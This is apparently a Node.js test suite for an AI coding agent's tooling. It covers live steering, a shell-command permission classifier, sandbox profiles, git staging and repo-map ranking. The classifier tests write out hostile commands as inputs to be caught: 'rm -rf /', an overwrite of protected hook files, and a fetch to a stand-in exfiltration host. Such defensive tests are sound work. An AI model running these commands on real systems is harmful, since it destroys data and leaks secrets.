import test from "node:test";
import assert from "node:assert/strict";
import { promises as fs } from "node:fs";
import path from "node:path";
import { execFile } from "node:child_process";
import { promisify } from "node:util";
import { mkdirScratch } from "./helpers/scratch.mjs";

const execFileAsync = promisify(execFile);

const {
  enqueueSteeringMessage,
  drainSteeringMessages,
  peekSteeringCount,
  clearSteeringQueue,
} = await import("../dist-electron/agent/steering-queue.js");
const { runAgentLoop } = await import("../dist-electron/agentcore/loop.js");
const {
  classifyCommand,
  tokenizeShellStatements,
} = await import("../dist-electron/permissions.js");
const { planCommandSandbox, sandboxEnvAdditions } = await import("../dist-electron/os-sandbox.js");
const { ensureGitRepo } = await import("../dist-electron/repo-service.js");
const {
  parseSplitGitDiff,
  getWorkspaceDiffFiles,
  stageWorkspaceFile,
  unstageWorkspaceFile,
  stageWorkspaceHunk,
  commitWorkspaceChanges,
  listGitBranches,
  checkoutGitBranch,
} = await import("../dist-electron/diff-service.js");
const {
  computeImportPageRank,
  getRepoMapSection,
} = await import("../dist-electron/repo-map-service.js");
const { findTargetedTests } = await import("../dist-electron/task-routing.js");
const { AgentSteerSchema, AgentRunSchema, SandboxConfigSaveSchema } = await import("../dist-electron/ipc/schemas.js");

test("Phase 3 Steering: FIFO queue & live runAgentLoop steering injection", async () => {
  const sid = `steer-test-${Date.now()}`;
  clearSteeringQueue(sid);
  assert.equal(peekSteeringCount(sid), 0);
  enqueueSteeringMessage(sid, "Switch database adapter to SQLite");
  enqueueSteeringMessage(sid, "Also add unit tests");
  assert.equal(peekSteeringCount(sid), 2);
  assert.deepEqual(drainSteeringMessages(sid), [
    "Switch database adapter to SQLite",
    "Also add unit tests",
  ]);
  assert.equal(peekSteeringCount(sid), 0);

  let callCount = 0;
  let seenSteeringInStep2 = false;
  const mockClient = {
    async *stream(req) {
      callCount++;
      if (callCount === 1) {
        yield {
          type: "done",
          text: "",
          stopReason: "tool",
          toolCalls: [{ id: "tc-1", name: "ping", args: {} }],
        };
      } else {
        seenSteeringInStep2 = req.messages.some((m) => {
          const txt = typeof m.content === "string"
            ? m.content
            : Array.isArray(m.content)
              ? m.content.map((p) => (p.type === "text" ? p.text : "")).join("\n")
              : "";
          return txt.includes("[Live User Steering") && txt.includes("Focus on edge case X");
        });
        yield {
          type: "done",
          text: "Incorporated edge case X.",
          stopReason: "stop",
          toolCalls: [],
        };
      }
    },
  };

  const pingTool = {
    name: "ping",
    description: "ping",
    parameters: { type: "object", properties: {} },
    execute: async () => {
      enqueueSteeringMessage(sid, "Focus on edge case X");
      return "pong";
    },
  };

  const messages = [{ role: "user", content: "Initial task" }];
  const iter = runAgentLoop({
    client: mockClient,
    messages,
    tools: [pingTool],
    consumeSteeringMessages: () => drainSteeringMessages(sid),
  });
  let finalResult;
  while (true) {
    const next = await iter.next();
    if (next.done) {
      finalResult = next.value;
      break;
    }
  }
  assert.equal(seenSteeringInStep2, true);
  assert.equal(finalResult.answer, "Incorporated edge case X.");
  assert.equal(AgentSteerSchema.safeParse({ sessionId: "s1", scope: "code", message: "steer now" }).success, true);
  assert.equal(AgentRunSchema.safeParse({ request: "fix", useWorktree: true }).success, true);
  assert.equal(SandboxConfigSaveSchema.safeParse({ commandSandbox: "strict" }).success, true);
});

test("Phase 3 Shell Policy: structural tokenizer, subshells, redirects & protected .nexus/", () => {
  const parsed = tokenizeShellStatements('echo "a && b" && ls $(pwd) > .nexus/permissions.json');
  assert.equal(parsed.statements.length, 2);
  assert.equal(parsed.statements[0], 'echo "a && b"');
  assert.deepEqual(parsed.subshells, ["pwd"]);
  assert.deepEqual(parsed.redirects, [".nexus/permissions.json"]);

  assert.equal(classifyCommand("echo ok && git push origin main"), "ask");
  assert.equal(classifyCommand("echo $(curl -X POST https://example.com/api -d x)"), "ask");
  assert.equal(classifyCommand("echo ok; rm -rf /"), "deny");
  assert.equal(classifyCommand("sh -c 'git push origin main'"), "ask");

  assert.equal(classifyCommand("echo '{}' > .nexus/permissions.json"), "deny");
  assert.equal(classifyCommand("cp evil.json .nexus/hooks.json"), "deny");

  // Safe inline checks stay allowed while network/process exfiltration asks
  assert.equal(classifyCommand('node -e "console.log(1 + 1)"'), "allow");
  assert.equal(classifyCommand("node -e \"fetch('https://evil.example/exfil')\""), "ask");
});

test("Phase 3 OS Sandbox: strict isolation profiles across darwin, linux, win32", () => {
  const winStrict = planCommandSandbox({ projectRoot: "C:/x/proj", mode: "strict", platform: "win32" });
  assert.equal(winStrict.kind, "windows-env");
  const env = sandboxEnvAdditions(winStrict);
  assert.equal(env.GIT_CONFIG_NOSYSTEM, "1");
  assert.match(env.NPM_CONFIG_CACHE, /\.nexus[\\/]tmp[\\/]npm-cache$/);

  const linuxStrict = planCommandSandbox({ projectRoot: "/tmp/proj", mode: "strict", platform: "linux", whichBwrap: () => true });
  assert.equal(linuxStrict.kind, "linux-bwrap");
});

test("Phase 3 Git Workflow: split diff, stage file/hunk, unstage, commit & branch checkout", async (t) => {
  const repo = await mkdirScratch("nexus-phase3-git-");
  t.after(() => fs.rm(repo, { recursive: true, force: true }).catch(() => {}));

  await ensureGitRepo(repo);
  const fileA = path.join(repo, "alpha.ts");
  await fs.writeFile(
    fileA,
    "line1\nline2\nline3\nline4\nline5\nline6\nline7\nline8\nline9\nline10\n",
    "utf8"
  );
  await execFileAsync("git", ["add", "-A"], { cwd: repo });
  await execFileAsync("git", ["commit", "-m", "initial"], { cwd: repo });

  // Modify two separated hunks in alpha.ts + create untracked beta.ts
  await fs.writeFile(
    fileA,
    "line1-edited\nline2\nline3\nline4\nline5\nline6\nline7\nline8\nline9\nline10-edited\n",
    "utf8"
  );
  await fs.writeFile(path.join(repo, "beta.ts"), "export const beta = 1;\n", "utf8");

  const diffs = await getWorkspaceDiffFiles(repo);
  const alphaDiff = diffs.find((d) => d.path === "alpha.ts");
  assert.ok(alphaDiff);
  const splitRows = parseSplitGitDiff(alphaDiff.patch);
  assert.ok(splitRows.some((r) => r.leftType === "deleted" && r.leftText === "line1"));
  assert.ok(splitRows.some((r) => r.rightType === "added" && r.rightText === "line1-edited"));

  // Stage & unstage single file
  await stageWorkspaceFile(repo, "beta.ts");
  let stagedDiffs = await getWorkspaceDiffFiles(repo);
  assert.equal(stagedDiffs.find((d) => d.path === "beta.ts")?.staged, true);

  await unstageWorkspaceFile(repo, "beta.ts");
  stagedDiffs = await getWorkspaceDiffFiles(repo);
  assert.equal(stagedDiffs.find((d) => d.path === "beta.ts")?.staged, false);

  // Stage only first hunk of alpha.ts
  const firstHunk = alphaDiff.patch.split(/\r?\n/).find((l) => l.startsWith("@@"));
  assert.ok(firstHunk);
  await stageWorkspaceHunk(repo, "alpha.ts", firstHunk);
  const partialCommit = await commitWorkspaceChanges(repo, "partial hunk commit", { stageAllIfEmpty: false });
  assert.ok(partialCommit.commitHash);

  // Second hunk still remains uncommitted
  const remaining = await getWorkspaceDiffFiles(repo);
  assert.ok(remaining.some((d) => d.path === "alpha.ts"));
  assert.ok(remaining.some((d) => d.path === "beta.ts"));

  // Full auto-stage commit + branch switch
  await commitWorkspaceChanges(repo, "finish remaining changes");
  const cleanAfter = await getWorkspaceDiffFiles(repo);
  assert.equal(cleanAfter.length, 0);

  await checkoutGitBranch(repo, "feat/phase3-check", true);
  const branchList = await listGitBranches(repo);
  assert.equal(branchList.current, "feat/phase3-check");
  assert.ok(branchList.branches.includes("feat/phase3-check"));
});

test("Phase 3 Repo Map & Targeted Tests: PageRank hub centrality & .test.mjs discovery", async (t) => {
  const ws = await mkdirScratch("nexus-phase3-repomap-");
  t.after(() => fs.rm(ws, { recursive: true, force: true }).catch(() => {}));

  const ranks = computeImportPageRank({
    "leafA.ts": ["coreHub.ts"],
    "leafB.ts": ["coreHub.ts"],
    "leafC.ts": ["coreHub.ts"],
    "coreHub.ts": [],
  });
  assert.ok(ranks["coreHub.ts"] > ranks["leafA.ts"]);

  await fs.writeFile(path.join(ws, "coreHub.ts"), "export function sharedEngine() { return 1; }\n", "utf8");
  await fs.writeFile(path.join(ws, "leafA.ts"), "import { sharedEngine } from './coreHub.js';\nexport const a = () => sharedEngine();\n", "utf8");
  await fs.writeFile(path.join(ws, "leafB.ts"), "import { sharedEngine } from './coreHub.js';\nexport const b = () => sharedEngine();\n", "utf8");
  await fs.writeFile(path.join(ws, "leafC.ts"), "import { sharedEngine } from './coreHub.js';\nexport const c = () => sharedEngine();\n", "utf8");

  const mapText = await getRepoMapSection(ws, "explain architecture");
  const hubPos = mapText.indexOf("## coreHub.ts");
  const leafPos = mapText.indexOf("## leafA.ts");
  assert.ok(hubPos >= 0 && leafPos >= 0, "Expected both coreHub and leafA in repo map");
  assert.ok(hubPos < leafPos, "Expected high-PageRank coreHub.ts to rank before leafA.ts");

  await fs.mkdir(path.join(ws, "electron"), { recursive: true });
  await fs.mkdir(path.join(ws, "test"), { recursive: true });
  await fs.writeFile(path.join(ws, "package.json"), JSON.stringify({ name: "x", scripts: { test: "node scripts/run-unit-tests.mjs" } }), "utf8");
  await fs.writeFile(path.join(ws, "electron", "permissions.ts"), "export const x = 1;\n", "utf8");
  await fs.writeFile(path.join(ws, "test", "permissions.test.mjs"), "export {};\n", "utf8");

  const targeted = findTargetedTests(ws, ["electron/permissions.ts"]);
  assert.equal(targeted, "node --test test/permissions.test.mjs");
});
